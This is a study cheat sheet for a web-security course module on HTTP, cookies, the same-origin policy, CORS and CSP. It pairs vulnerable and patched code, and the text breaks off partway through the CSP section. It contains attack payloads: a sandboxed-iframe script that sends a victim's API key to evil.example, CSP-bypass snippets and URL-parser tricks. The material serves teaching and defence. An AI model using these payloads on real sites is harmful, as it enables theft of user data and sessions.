# Module 06 cheat sheet: Web fundamentals for attackers

> Plain-English notes for [Module 06](../modules/06-web-fundamentals/README.md). Read this when you don't have time to reread the module, or when you've forgotten everything. Every important fact, header, cookie attribute, number and lab answer is here, explained simply.
>
> **Spoiler note:** the lab answers (part 4) are written out in full.

**Contents**

1. [What this module is about](#1-what-this-module-is-about)
2. [Key terms](#2-key-terms)
3. [Topic by topic](#3-topic-by-topic)
   - [3.1 Mental model: a chain of parsers (README §1)](#31-mental-model-a-chain-of-parsers-readme-1)
   - [3.2 HTTP semantics that matter for security (§2)](#32-http-semantics-that-matter-for-security-readme-2)
   - [3.3 Cookies, in detail (§3)](#33-cookies-in-detail-readme-3)
   - [3.4 The Same-Origin Policy (§4)](#34-the-same-origin-policy-readme-4)
   - [3.5 CORS in full detail (§5)](#35-cors-in-full-detail-readme-5)
   - [3.6 Content Security Policy (§6)](#36-content-security-policy-readme-6)
   - [3.7 Security headers: a field guide (§7)](#37-security-headers-a-field-guide-readme-7)
   - [3.8 Browser processes and Site Isolation (§8)](#38-browser-processes-and-site-isolation-readme-8)
   - [3.9 HTTP request smuggling (§9)](#39-http-request-smuggling-readme-9)
   - [3.10 Web cache poisoning and deception (§10)](#310-web-cache-poisoning-and-deception-readme-10)
   - [3.11 Auditing one response like an attacker (§11)](#311-auditing-one-response-like-an-attacker-readme-11)
   - [3.12 Further reading and ethics](#312-further-reading-and-ethics)
4. [Labs, with full answers](#4-labs-with-full-answers)
5. [Commands to remember](#5-commands-to-remember)
6. [Defense in depth](#6-defense-in-depth)
7. [Common mistakes](#7-common-mistakes)
8. [Interview questions, with short answers](#8-interview-questions-with-short-answers)
9. [If you remember nothing else](#9-if-you-remember-nothing-else)

---

## 1. What this module is about

You already know HTTP well enough to build websites. This module teaches it well enough to **attack** them.

The main idea is that **almost every web bug is a disagreement between two programs**:
- A **browser and a server** disagree about which origin (website) a response belongs to.
- A **proxy and an app** disagree about where one request ends and the next begins.
- A **CDN and a framework** disagree about what a URL means.

The module covers:
- HTTP messages byte by byte, and how body length is decided (`Content-Length` vs `Transfer-Encoding`)
- The **Same-Origin Policy** (SOP) and its escape hatches: **CORS**, **cookies**, `postMessage`
- The headers that harden a page: **CSP**, **HSTS**, **COOP/COEP/CORP** and friends
- How the browser splits itself into processes, and why **Spectre** changed that
- The two classic "two parsers disagree" bugs: **request smuggling** and **web cache poisoning / deception**

Everything in Modules 07 to 12 builds on this.

> **The one big idea:** the web is a chain of independent parsers (browser, CDN, proxy, app). Each one decides for itself where a message starts and ends, which host it's for, and who may read the answer. Wherever two of them **disagree**, there's probably a bug. And only the **browser** enforces SOP, CORS, SameSite and CSP: the server just *declares* a policy in headers.

**Before this module:** Module 02 (TCP, TLS, DNS) and Module 01 (threat modeling). You need Python 3.10+ and `curl`. Optional: Burp Suite Community or OWASP ZAP to watch raw traffic. Both labs use only the Python standard library.

**After this module you should be able to:**
- Explain HTTP/1.1 framing (`Content-Length` vs `Transfer-Encoding`) and how HTTP/2 changes it, well enough to work out CL.TE and TE.CL smuggling yourself.
- Explain SOP precisely: what an **origin** is, what a **site** is, what SOP blocks (reads) and what it doesn't (most writes and embeds).
- Exploit a reflected-Origin CORS policy and a `null`-origin allowlist, and fix them with an exact-match allowlist plus `Vary: Origin`.
- Design cookie attributes (`Secure`, `HttpOnly`, `SameSite`, `Domain`, `Path`, `__Host-` / `__Secure-`) and say what each one does and doesn't stop.
- Design a strict CSP with nonces and `strict-dynamic`, and explain the common bypasses (JSONP, allowlisted CDNs, `base-uri`, script gadgets).
- Explain browser process isolation, Site Isolation, and why Spectre forced COOP/COEP and CORP.
- Exploit web cache deception against a toy CDN and fix both the origin and the cache.
- Detect URL-parser differentials, smuggling and cache abuse from logs.

---

## 2. Key terms

| Term | Plain meaning |
|---|---|
| **Origin** | The triple **scheme + host + port**, e.g. `https://app.bank.example:443`. The unit the browser isolates. |
| **Site** | **Scheme + registrable domain**, e.g. `https://bank.example`. Looser than origin: all subdomains of `bank.example` are the same site. |
| **Registrable domain / eTLD+1** | The part of a hostname you can buy: one label plus the public suffix. `app.bank.example` → `bank.example`. |
| **Public Suffix List (PSL)** | The browser's list of suffixes like `.com`, `.co.uk`, `github.io` under which anyone can register a name. Used to work out the "site". |
| **Same-Origin Policy (SOP)** | The browser rule: a page may **read** data only from its own origin. It may still *send* requests and *embed* things cross-origin. |
| **Cross-origin / same-origin** | Different / identical origins. |
| **Cross-site / same-site** | Different / identical sites. `blog.bank.example` and `app.bank.example` are cross-origin but **same-site**. |
| **Opaque origin / `null`** | The "no real origin" given to sandboxed iframes, `data:` URLs, `file:` pages and some redirects. Sent as the string `null`. |
| **CORS** | Cross-Origin Resource Sharing. Response headers where a server says "this other origin may read my response". A loosening of SOP. |
| **ACAO / ACAC** | Short for `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials`, the two key CORS response headers. |
| **Preflight** | An `OPTIONS` request the browser sends *before* an unusual cross-origin request, to ask permission. |
| **Credentials** | Cookies (and HTTP auth) the browser attaches automatically. `fetch(url, {credentials:'include'})` asks for them. |
| **CSRF** | Cross-Site Request Forgery: an evil site makes your browser *send* a request (with your cookies) to another site. Module 08. |
| **XSS** | Cross-Site Scripting: attacker JavaScript runs inside the real site's page, with its origin. Module 08. |
| **XSSI** | Cross-Site Script Inclusion: loading someone's private data as a `<script>` from your page to leak it. |
| **JSONP** | An old trick: an endpoint wraps JSON in a function call you name (`?callback=foo`), so it can be loaded as a script. Useful to attackers. |
| **CSP** | Content Security Policy: a header listing which scripts, styles, frames a page may use. Limits what injected code can do. |
| **Nonce** | "Number used once". In CSP: a random value per response; only `<script>` tags carrying it may run. |
| **HSTS** | HTTP Strict Transport Security: "only ever contact me over HTTPS". |
| **COOP / COEP / CORP** | Cross-Origin Opener / Embedder / Resource Policy headers. Isolation headers added after Spectre. |
| **CORB / ORB** | Cross-Origin Read Blocking / Opaque Response Blocking: the browser refuses to let cross-origin HTML/JSON/XML into a page loading it as an image or script. |
| **Renderer process** | The sandboxed browser process that runs a site's HTML and JavaScript. |
| **Site Isolation** | Chrome putting each site in its own renderer process, including cross-site iframes. |
| **Spectre** | A 2018 CPU flaw: code can read memory in its own process through speculative execution and precise timers. |
| **XS-Leaks** | Cross-site leaks: learning small facts about another site (e.g. "is the user logged in?") from side effects like timing or error events. |
| **Fetch Metadata** | `Sec-Fetch-Site`, `Sec-Fetch-Mode`, `Sec-Fetch-Dest`, `Sec-Fetch-User` request headers the browser adds to say where a request came from. Pages can't forge them. |
| **Front-end / back-end** | In a server chain: the front-end is the CDN, load balancer or WAF users connect to; the back-end is the app server behind it. |
| **Keep-alive / connection reuse** | Sending many HTTP requests over one TCP connection. Front-ends mix many users' requests on one back-end connection. |
| **Framing** | How a parser decides where a message (and its body) ends. |
| **CL / TE** | `Content-Length` (body is N bytes) / `Transfer-Encoding: chunked` (body comes in sized chunks ending with a 0 chunk). |
| **Request smuggling** | Hiding a second request inside the body of the first, because front-end and back-end disagree about framing. |
| **CDN / shared cache** | A server between users and the origin that stores responses and gives the same stored copy to many users. |
| **Origin (server)** | In caching talk, "the origin" also means the real app server behind the CDN. Context tells you which meaning. |
| **Cache key** | What the cache uses to decide "is this the same request?". Usually method + host + path + query. |
| **Unkeyed input** | Anything the app uses to build the response that is *not* in the cache key (e.g. `X-Forwarded-Host`, `Cookie`). |
| **Cache poisoning** | Attacker gets a **malicious** response stored and served to many users. Attacker → victims. |
| **Cache deception** | Attacker tricks a victim into getting their **private** page stored, then reads it. Victim → attacker. |
| **`Vary`** | Response header naming request headers that change the response. Tells caches to include them in the key. |
| **Parser differential** | Two programs parsing the same input differently. The root cause of most bugs in this module. |
| **WHATWG / RFC 3986** | The two main URL specs. WHATWG = what browsers do. RFC 3986 = what many server libraries do. They disagree. |
| **MITM** | Man-in-the-middle: an attacker on the network path who can read and change traffic. |
| **CSPRNG** | Cryptographically secure random number generator: output nobody can predict. |

---

## 3. Topic by topic

### 3.1 Mental model: a chain of parsers (README §1)

**One-line idea:** a web request isn't "client calls server". It passes through a chain of separate programs, each parsing it its own way.

**Analogy:** a letter passes through a mail room, a sorting office and a receptionist. If the mail room thinks the envelope holds one letter and the receptionist thinks it holds two, someone can slip in an extra letter.

The chain, from the user outwards:

1. **The browser** (the policy enforcer). Each tab runs in its own **renderer process** with its own JavaScript memory and page. There is an "SOP wall" between tabs from different origins. A shared **network service** inside the browser holds the cookie jar (SameSite rules), runs CORS checks, CORB/ORB, HSTS and mixed-content blocking.
2. Over TLS to the **CDN / cache** (parser #1). It parses the URL and picks a cache key.
3. **Load balancer / reverse proxy** (parser #2). It decides where each request ends: **framing**.
4. **App server / framework router** (parser #3).
5. Anything the app uses to fetch URLs (parser #4…), the SSRF territory of Module 10.

**The three ideas that cover most of this module:**

1. **Only the browser enforces SOP, CORS, SameSite and CSP.** The server only *declares* a policy in headers. Attackers either trick the browser (through an official escape hatch) or skip it entirely. `curl` ignores CORS, so **CORS never protects a server from direct requests**.
2. **SOP mostly protects reads, not writes.** A page on `evil.example` can *send* a form POST to `bank.example` with cookies attached (if SameSite allows). It just can't *read* the answer. CSRF lives in that gap (Module 08).
3. **Every pair of parsers that disagree is a possible bug.**
   - Framing disagreements → request smuggling.
   - URL disagreements → SSRF bypasses, cache deception, auth bypasses.
   - Origin-string disagreements → CORS bypasses.

> **Interview tip:** asked "what is the same-origin policy?", don't stop at "scheme, host and port must match". Say what it **restricts** (cross-origin *reads* of responses, DOM access, storage), what it **allows** (cross-origin writes like forms and navigations, and embeds like `<img>`, `<script>`, `<iframe>`), and name the opt-outs (**CORS** and **`postMessage`**). That answer shows real understanding.

---

### 3.2 HTTP semantics that matter for security (README §2)

#### The message on the wire (§2.1)

An HTTP/1.1 request is lines of text, ending each line with `\r\n` (carriage return + line feed, "CRLF"). Headers end at a blank line. Then comes an optional body.

```
POST /transfer?x=1 HTTP/1.1          <- request line: method, target, version
Host: bank.example                   <- required in 1.1; picks the website
Cookie: session=abc
Content-Type: application/x-www-form-urlencoded
Content-Length: 21                   <- "the body is 21 bytes"
                                     <- blank line = end of headers
to=mallory&amount=100                <- exactly 21 bytes of body
```

The rules attackers care about (RFC 9110):

| Concept | Rule | Why attackers care |
|---|---|---|
| **Safe methods** | GET, HEAD, OPTIONS and TRACE "should not" change anything | An app that changes state on GET (e.g. `/logout`, `/approve?id=`) can be CSRF'd even with `SameSite=Lax`, because Lax still sends cookies on top-level GET navigations |
| **Idempotent** | PUT and DELETE can be repeated with the same result | Proxies that retry can make a non-idempotent POST happen twice |
| **`Host`** | Picks the virtual host. Apps often use it to build absolute URLs | **Host-header injection**: password-reset links pointing to the attacker's domain; cache poisoning |
| **`X-Forwarded-*`** | Not a standard. The standard is `Forwarded` (RFC 7239) | Trusting them from untrusted hops lets attackers fake their IP and dodge rate limits (Module 11) |
| **3xx + `Location`** | The client follows the redirect | Open redirects (Module 08), SSRF redirect bypasses (Module 10) |
| **Header names are case-insensitive**; duplicate list headers are joined with a comma | — | Tiers handling duplicate `Content-Length`, `Host` or `Authorization` differently is a differential |

#### Message framing: the root of request smuggling (§2.2)

How does a server know where a body ends? RFC 9112 §6:

1. If **`Transfer-Encoding: chunked`** is present, the body is a series of chunks, each `<size in hex>\r\n<data>\r\n`, ending with `0\r\n\r\n`. Then **`Content-Length` must be ignored**, and a server should treat the message as an error (or drop the CL).
2. Otherwise **`Content-Length`** gives the byte count.
3. HTTP/1.1 connections are **reused** (keep-alive), and front-ends send **many users' requests over one back-end connection**, one after another.

If front-end and back-end disagree about the body length, the leftover bytes become **the start of the next request** on that shared connection. And the next request belongs to someone else. That is HTTP request smuggling ([§3.9](#39-http-request-smuggling-readme-9)).

#### URL parsing differentials (§2.3)

**One-line idea:** two URL parsers read the same string and see different hosts or paths.

Browsers follow the **WHATWG URL Standard**. Many server libraries follow **RFC 3986**. They disagree on many inputs:

| Input | What happens |
|---|---|
| `http://evil.example\@good.example/` | WHATWG treats `\` as `/`, so host = **evil.example**. An RFC 3986 parser sees userinfo `evil.example\`, so host = **good.example**. |
| `http://good.example#@evil.example/` | Host = good.example (`#` starts the fragment) |
| `http://good.example%2F@evil.example/` | Host = **evil.example**. `good.example/` is just the (decoded) username part |
| `http://127.1/`, `http://2130706433/` | Shorthand forms of 127.0.0.1 (Module 10) |
| `http://[::ffff:127.0.0.1]/` | IPv6 way of writing IPv4 loopback |
| `HTTP://GOOD.EXAMPLE./` | Trailing dot: a different string, same DNS name |
| `/\evil.example` | Browsers treat it as `//evil.example` (another site), so an "only relative paths" check becomes an open redirect |

(The `user@host` part of a URL is called **userinfo**. Everything before `@` is a username, not the host, which is why `https://bank.example@evil.com/` goes to evil.com.)

**Where this bites:**
- **Allowlist checks:** "is the redirect target on our domain?" runs on one parser; the actual fetch or navigation runs on another.
- **Path normalization:** `/static/..%2fadmin`, `/admin;foo`, `/admin/.`, `//admin`, Unicode tricks like `/ａdmin` (a full-width "a"). If the proxy normalizes one way and the app another, a proxy rule blocking `/admin` can be bypassed.

> **Pitfall:** checking a URL with a regex and then fetching it with a library is a differential by design. **Parse once**, with the same parser that will do the action, then check the *parsed parts* (scheme, host, port). Never check the raw string.

**Vulnerable:**
```python
def safe_redirect(url):
    if url.startswith("https://bank.example"):   # string check
        return redirect(url)
# https://bank.example.evil.com/   -> passes
# https://bank.example@evil.com/   -> passes; the browser goes to evil.com
```

**Patched:**
```python
from urllib.parse import urlsplit
ALLOWED_HOSTS = {"bank.example", "www.bank.example"}
def safe_redirect(url):
    u = urlsplit(url)
    if u.scheme == "https" and u.hostname in ALLOWED_HOSTS and u.username is None and u.port in (None, 443):
        return redirect(url)
    if url.startswith("/") and not url.startswith(("//", "/\\")):   # relative paths only
        return redirect(url)
    abort(400)
```

**Why it works:** the decision uses the *parsed* hostname against an exact set, and any userinfo is rejected, so the `@` trick is gone. Relative paths must start with one `/` not followed by `/` or `\`.

**What it doesn't cover:** the browser may still parse differently from `urlsplit` (WHATWG strips tabs and newlines, and treats `\` as `/`). Also reject any URL containing `\`, control characters or whitespace to close most of that gap. Even better: redirect to an **identifier** (`?next=orders`) that the server maps to a path, so no user-supplied URL is ever sent back.

**How to detect it:** for every redirect and outbound fetch, log the **parsed host next to the raw URL**. Alert when the raw string contains `@`, `\`, `%2f`, `%00` or a trailing dot.

---

### 3.3 Cookies, in detail (README §3)

#### How it works (§3.1)

**One-line idea:** a cookie is a small value the server asks the browser to store and send back automatically. The attributes decide *when* it's sent and *who* can touch it.

**Analogy:** a wristband at a festival. The attributes are the rules on it: "only valid at the main gate" (`Path`), "not valid if you came from another festival" (`SameSite`), "can't be taken off by hand" (`HttpOnly`).

A good session cookie:
```
Set-Cookie: __Host-sid=8f2c...; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600
```
- `__Host-` = name prefix with extra browser rules
- `Path=/` = sent for every path
- `Secure` = HTTPS only
- `HttpOnly` = JavaScript can't read it
- `SameSite=Lax` = limits cross-site sending
- `Max-Age=3600` = expires after 3600 seconds (1 hour)

| Attribute | What it does | Stops | Does NOT stop |
|---|---|---|---|
| **`Secure`** | Only sent over HTTPS. Browsers also refuse to let `http://` pages *set* a Secure cookie (see note) | Passive sniffing; a MITM reading the cookie | A MITM *writing* a non-Secure cookie with the same name (**cookie tossing**). Use `__Host-` |
| **`HttpOnly`** | Invisible to `document.cookie` | XSS *stealing* the cookie | XSS *using* the session: it can still call `fetch('/api', {credentials:'include'})` as the user |
| **`SameSite=Strict`** | Never sent on cross-site requests, not even when you click a link to the site | CSRF, cross-site leaks | Same-*site* attackers (a sibling subdomain); XSS |
| **`SameSite=Lax`** | Sent on cross-site **top-level navigations with safe methods** (GET), e.g. clicking a link. **Default in Chromium if the attribute is missing** | CSRF via POST, iframes, `fetch`, `<img>` | State-changing GET endpoints; same-site attackers; Chrome's **2-minute "Lax+POST" window** for cookies set *without* an explicit SameSite |
| **`SameSite=None`** | Always sent. **Requires `Secure`** | Nothing | — |
| **`Domain=example.com`** | Sent to example.com **and every subdomain** | — | It *widens* exposure: any hacked subdomain can read or overwrite it |
| **(no `Domain`)** | **Host-only** cookie: only the exact host that set it | Subdomains reading it | Subdomains *writing* a same-named cookie with `Domain=example.com` (cookie tossing) |
| **`Path=/x`** | Only sent for paths under `/x` | **Not a security boundary** | Same-origin pages on other paths can read it through an iframe's `document.cookie` |
| **`__Secure-` prefix** | Browser rejects the cookie unless it's set with `Secure` from an https page | Downgrade/injection by http pages | — |
| **`__Host-` prefix** | Requires `Secure`, `Path=/`, and **no** `Domain` | Cookie tossing from sibling subdomains or a MITM | XSS on the same host |

> **Note:** the rule that http:// pages can't set `Secure` cookies ("Strict Secure Cookies": an insecure page can't set a `Secure` cookie or overwrite an existing one) shipped in Chrome 52 and Firefox 52, around 2016–2017.

#### "Site" versus "origin" (§3.2)

This is the most common misunderstanding in web security.

- **Origin** = (scheme, host, port). Example: `https://app.bank.example:443`.
- **Site** = scheme + **registrable domain** (eTLD+1, from the Public Suffix List). Example: `https://bank.example`.
- `a.github.io` and `b.github.io` are **different sites**, because `github.io` is on the PSL (anyone can get a subdomain there).

| Uses **origin** | Uses **site** |
|---|---|
| SOP, CORS | `SameSite` cookies, Fetch Metadata's `same-site` |

So `https://blog.bank.example` and `https://app.bank.example` are **cross-origin but same-site**. An XSS or subdomain takeover on the blog **defeats SameSite** for the app: requests from the blog count as same-site, so even `SameSite=Strict` cookies are sent.

#### How it breaks: cookie tossing (§3.3)

**One-line idea:** a sibling subdomain plants a cookie with the same name as yours, so the server reads the attacker's value instead of the victim's.

Step by step:
1. The attacker controls `http://forum.bank.example` (any subdomain, or is a MITM on plain http).
2. It sends: `Set-Cookie: sid=ATTACKER; Domain=bank.example; Path=/api`
3. The victim's browser now has **two** `sid` cookies for `app.bank.example`. On a request to `/api/...` it sends:
   `Cookie: sid=ATTACKER; sid=VICTIM` (cookies with a **longer Path are listed first**).
4. The server reads the first one. The victim is now working inside the **attacker's** session.
5. That enables **login CSRF / session fixation** (Module 09): e.g. the victim saves their card details into the attacker's account.

**The fix:** name the session cookie **`__Host-sid`**. A sibling can't set a `__Host-` cookie for your host, because `Domain` is forbidden on it, and a non-Secure (http) page can't set it at all.

**What the fix doesn't cover:** XSS on the host itself.

> **In production:** default session cookie = `__Host-` + `Secure` + `HttpOnly` + `SameSite=Lax` (or `Strict` for high-risk apps). Never scope session cookies with `Domain=` unless you must share sessions across subdomains. If you do, every subdomain (marketing CMS, status page, forgotten staging) becomes part of your trusted base.

---

### 3.4 The Same-Origin Policy (README §4)

#### How it works (§4.1)

**One-line idea:** a page may read only its own origin's data. It can still send requests and embed things from anywhere.

**Analogy:** you can post a letter to any company and they will act on it. You just can't open *their* mail.

Two URLs are same-origin **only if scheme, host and port all match**. `https://a.com`, `http://a.com` and `https://a.com:8443` are three different origins.

| Action | Same-origin | Cross-origin |
|---|---|---|
| **DOM access** (`iframe.contentWindow.document`) | Yes | **No** (only `location`, `postMessage`, `close` and a few others) |
| **Read a fetch/XHR response** | Yes | **No**, unless CORS allows it |
| **Storage**: localStorage, IndexedDB, cookies* | Yes | **No** (*cookies follow their own, looser rules) |
| **Send a request** (form POST, img, script src) | Yes | **Yes** ← the *write gap*: CSRF |
| **Embed** (img, script, css, iframe, media) | Yes | **Yes** ← the *embed gap*: JSONP, XSSI, CSS leaks |
| **Navigate** (top-level, `window.open`) | Yes | Yes |

The embed gap explains two old problems:
- `<script src="https://api.example/user.js">` leaking data (**XSSI**): a cross-origin script can be *run* but not *read* as text. If the "script" contains your private data as JavaScript, running it can leak it.
- **JSONP** exists because of the same rule.

#### Opaque origins and `null` (§4.2)

Some pages have no real origin. This is an **opaque origin**, and it is sent as the string **`"null"`**:
- sandboxed iframes without `allow-same-origin`
- `data:` URLs
- some redirect chains
- `file:` pages

Each opaque origin is unique and equal to nothing. **But the string `"null"` is the same for all of them.** So a CORS allowlist containing `null` allows **every attacker who can create a sandboxed iframe**, which is anyone.

#### Escape hatches (§4.3)

| Escape hatch | What it does | How it goes wrong |
|---|---|---|
| **`document.domain`** | Two subdomains set it to a shared parent and become same-origin | **Deprecated**: Chrome now ignores it unless origin-keyed agent clustering is disabled |
| **`postMessage`** (Module 08) | An explicit message channel between windows | Not checking `event.origin` when receiving; sending to `"*"` |
| **CORS** | The server opts in to cross-origin *reads* | See next section |

---

### 3.5 CORS in full detail (README §5)

#### How it works (§5.1)

**One-line idea:** CORS is the server saying, in response headers, "this other origin is allowed to read my reply". The browser sends an `Origin` header and decides whether JavaScript gets the body.

**Analogy:** a bouncer (the browser) holding a guest list written by the club (the server). The bouncer checks names letter for letter. A club that writes "whoever asks" on the list has no list.

**Key point:** the server **always receives and processes** the request. CORS only controls whether the calling page can **read the answer**.

**Simple requests** (no preflight). All of these must be true:
- method is GET, HEAD or POST
- only "CORS-safelisted" headers (like `Accept`, `Accept-Language`, `Content-Language`)
- `Content-Type` is one of `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`

These are exactly the requests an HTML form could already send in 1999, so CORS gives no new *sending* power.

What happens for a simple credentialed request:
1. Evil page JS calls `fetch(url, {credentials:'include'})`.
2. The browser attaches the cookie (if SameSite allows) and adds `Origin: https://evil.example`.
3. The API **processes the request** and replies `200` with some ACAO/ACAC headers.
4. The browser runs the **CORS check**: is ACAO exactly `https://evil.example`? Is ACAC exactly `true`?
5. Yes → JS gets the body. No → JS gets a `TypeError` and the body is thrown away.

**Preflighted requests** = anything else: PUT/DELETE, `Content-Type: application/json`, custom headers like `Authorization` or `X-Requested-With`.

```
browser -> OPTIONS /api/account                 (no cookies)
           Origin: https://app.example
           Access-Control-Request-Method: PUT
           Access-Control-Request-Headers: content-type,x-csrf
server  -> 204
           Access-Control-Allow-Origin: https://app.example
           Access-Control-Allow-Credentials: true
           Access-Control-Allow-Methods: PUT
           Access-Control-Allow-Headers: content-type, x-csrf
           Access-Control-Max-Age: 600         (browser caches this answer 600 s)
browser -> PUT /api/account                     (only now, with cookies)
server  -> 200 + ACAO + ACAC                    (CORS check runs again)
```

The preflight is the **one case where CORS stops a request from being sent at all**.

**The CORS check** (Fetch spec §4.10). `browser_sim.py` in Lab 06.1 implements it:
1. There must be **exactly one** `Access-Control-Allow-Origin` value.
2. If credentials are **not** included and ACAO is `*`, pass.
3. ACAO must equal the page's origin **byte for byte**.
4. If credentials **are** included, `Access-Control-Allow-Credentials` must be exactly `true`.

**The rule that makes CORS safe by default: `*` can't be combined with credentials.** So a lazy `*` can only ever expose public data. Developers who need credentials then "fix the CORS error" by **copying the request's `Origin` back into ACAO**. That is the vulnerability.

#### How it breaks (§5.2)

| Bug | Vulnerable logic | Bypass |
|---|---|---|
| **Reflected origin** | `ACAO = request.Origin; ACAC = true` | Any site reads private data (Lab 06.1) |
| **`null` allowlisted** | `if origin in ["null", "https://app"]` | Sandboxed iframe: `<iframe sandbox="allow-scripts" srcdoc="<script>fetch(...)</script>">` |
| **Prefix match** | `origin.startswith("https://app.bank.example")` | `https://app.bank.example.evil.com` |
| **Suffix match** | `origin.endswith("bank.example")` | `https://evilbank.example` |
| **Unescaped regex** | `re.match(r"https://.*bank.example", o)` | `https://bankXexample.evil` (`.` matches any character); a missing `$` anchor also lets extra text through |
| **Trusting all subdomains** | `endswith(".bank.example")` | XSS or takeover on *any* subdomain = full API read |
| **Trusting http origins** | `http://app.bank.example` allowed | A MITM on http injects script into that origin |
| **Missing `Vary: Origin`** | ACAO computed per request but cached | Cache serves `ACAO: https://app` to others (DoS) or the attacker's ACAO to victims |
| **`Allow-Headers` reflected** | Echo `Access-Control-Request-Headers` back | Combined with reflected origin, allows `Authorization` from any origin |

**Vulnerable** (from the lab's `vulnerable/server.py`):
```python
def add_cors_headers(self):
    origin = self.headers.get("Origin")
    if origin:
        self.send_header("Access-Control-Allow-Origin", origin)   # trusts everyone
        self.send_header("Access-Control-Allow-Credentials", "true")
```

**The attack, step by step:**
1. The victim is logged in to `api.bank.example`; the session cookie allows cross-site sending.
2. The victim visits the attacker's page, which contains:
```html
<iframe sandbox="allow-scripts" srcdoc="
<script>
fetch('https://api.bank.example/api/account', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://evil.example/log?k=' + d.api_key));
</script>"></iframe>
```
3. The browser sends the request with the victim's cookie and `Origin: null` (the iframe is sandboxed).
4. The server reflects `ACAO: null` + `ACAC: true`. The CORS check passes.
5. The script reads `api_key` and sends it to evil.example.

Using a sandboxed iframe also beats servers that only allowlist `null` "for local development".

**Patched:**
```python
ALLOWED_ORIGINS = frozenset({"https://app.bank.example"})
def add_cors_headers(self):
    self.send_header("Vary", "Origin")
    origin = self.headers.get("Origin")
    if origin is not None and origin in ALLOWED_ORIGINS:
        self.send_header("Access-Control-Allow-Origin", origin)
        self.send_header("Access-Control-Allow-Credentials", "true")
```

**Why it works:** the browser compares exact strings. An exact-string set on the server mirrors that, with no parsing to get wrong. Unknown origins get **no** ACAO at all, so the check fails at step 1. `Vary: Origin` keeps caches honest.

**What it doesn't cover:**
- **CSRF**: requests are still *sent* with cookies.
- **XSS on an allowlisted origin**: the attacker then *is* that origin.
- **Non-browser clients**: CORS isn't authentication.

**How to detect it:**
- **Scan:** for every route send `Origin: https://canary.invalid` and `Origin: null`; alert if either comes back in ACAO.
- **Logs:** authenticated requests to JSON endpoints with an `Origin` that isn't on the allowlist.
- **Code:** grep for `Access-Control-Allow-Origin` set from a variable (Semgrep rule in Module 12).

> **Pitfall:** "We use bearer tokens in `Authorization`, so CORS doesn't matter." It matters *less*, since the browser doesn't attach those tokens automatically. But if the token is in `localStorage` and the API reflects origins, XSS on *any* allowlisted origin still reaches it. And many "token" APIs quietly also accept a cookie.

#### Private Network Access (§5.3)

**One-line idea:** stop public websites quietly attacking your router or localhost services.

Chrome's **Private Network Access** (formerly "CORS-RFC1918") sends a preflight with `Access-Control-Request-Private-Network: true` before a public site can request a private IP (`192.168.0.1`, `127.0.0.1`). The device must reply `Access-Control-Allow-Private-Network: true`.

It targets drive-by attacks on routers and on localhost dev servers. **But** rollout has been slow and it has been reworked into a permission-prompt model, so don't rely on it alone. For local services: **bind to localhost AND require authentication.**

---

### 3.6 Content Security Policy (README §6)

#### How it works (§6.1)

**One-line idea:** CSP is a response header that tells the browser which scripts (and styles, frames…) a page may run. It's a **seatbelt for XSS, not a fix**: it limits what injected code can do.

**Analogy:** a guest list for scripts. With a nonce, each night's list has a new secret password, so a gatecrasher can't reuse last night's.

The recommended **strict CSP** (from Google's research, "CSP Is Dead, Long Live CSP!", Weichselbaum et al., CCS 2016):
```
Content-Security-Policy:
  script-src 'nonce-r4nd0mPerResponse' 'strict-dynamic' https: 'unsafe-inline';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  report-to csp-endpoint
```

How the browser decides for each script:

| Script on the page | Result | Why |
|---|---|---|
| `<script nonce="r4nd0mPerResponse" src="/app.js">` | **Runs** | Nonce matches |
| `<script src="/app.js">` | **Blocked** | No nonce |
| `<script>alert(1)</script>` (injected) | **Blocked** | No nonce |
| app.js creates a `<script src="/chunk.js">` and appends it | **Runs** | `'strict-dynamic'`: trust passes to scripts a trusted script creates |
| `'unsafe-inline'` and `https:` in the policy | **Ignored** by modern browsers | They're only fallbacks for old browsers without CSP2/CSP3 |

> **Precision note:** strictly, `'unsafe-inline'` is ignored when a **nonce or hash** is present (CSP2), and host sources like `https:` are ignored when **`'strict-dynamic'`** is present (CSP3). With both nonce and `'strict-dynamic'` in the policy, both are ignored.

**Key properties:**
- The **nonce must be unpredictable and new for every response**: at least **128 bits** from a CSPRNG. A static nonce is no better than `'unsafe-inline'`.
- **`'strict-dynamic'`** removes the need for host allowlists, which are the main source of bypasses.
- **`object-src 'none'`** kills plugin-based bypasses (Flash, `<object>`).
- **`base-uri 'none'`** stops an injected `<base href=//evil>` from re-pointing relative script URLs.
- **Hashes** (`'sha256-...'`) work for static inline scripts and for static sites that can't generate nonces.

#### How it breaks: bypasses (§6.2)

| Policy weakness | Bypass |
|---|---|
| `script-src 'self'` with a user-upload path or JSONP endpoint on your own site | `<script src="/api/jsonp?callback=alert(1)//">` |
| Allowlisted CDN (`https://cdnjs.cloudflare.com`) | Load an old AngularJS from it and use template injection: `<div ng-app>{{constructor.constructor('alert(1)')()}}</div>` |
| `'unsafe-inline'` without a nonce | No protection against inline injection at all |
| `'unsafe-eval'` | Injected data that reaches `eval`, `setTimeout(string)` or `Function()` |
| Missing `base-uri` | `<base href="https://evil/">` turns `<script nonce=.. src="app.js">` into evil's script |
| Nonce reflected in a cacheable page, or a static nonce | The attacker reads the nonce and reuses it |
| Dangling markup with nonce theft | `<script src=//evil/x?` swallows the next nonce'd tag (mostly fixed: browsers now hide the `nonce` attribute) |
| Script gadgets in frameworks | Libraries that turn `data-*` attributes into code (Lekies et al., CCS 2017) |
| Only `Content-Security-Policy-Report-Only` | Reports problems, never blocks anything |

> **Interview tip:** "Does CSP prevent XSS?" **No.** It makes XSS harder to exploit. The fix for XSS is contextual output encoding (Module 08). A strict nonce + `strict-dynamic` policy stops most injected-script payloads, but not HTML injection for phishing, dangling-markup data theft, or script gadgets in an already-trusted library.

#### Vulnerable → patched policy (§6.3)

```
# Vulnerable: host allowlist + unsafe-inline (common in the wild)
Content-Security-Policy: script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net https://www.google.com

# Patched: nonce-based strict CSP
Content-Security-Policy: script-src 'nonce-{{nonce}}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'
```

Generating a fresh nonce per response (Python):
```python
nonce = base64.b64encode(os.urandom(18)).decode()        # 18 bytes = 144 bits
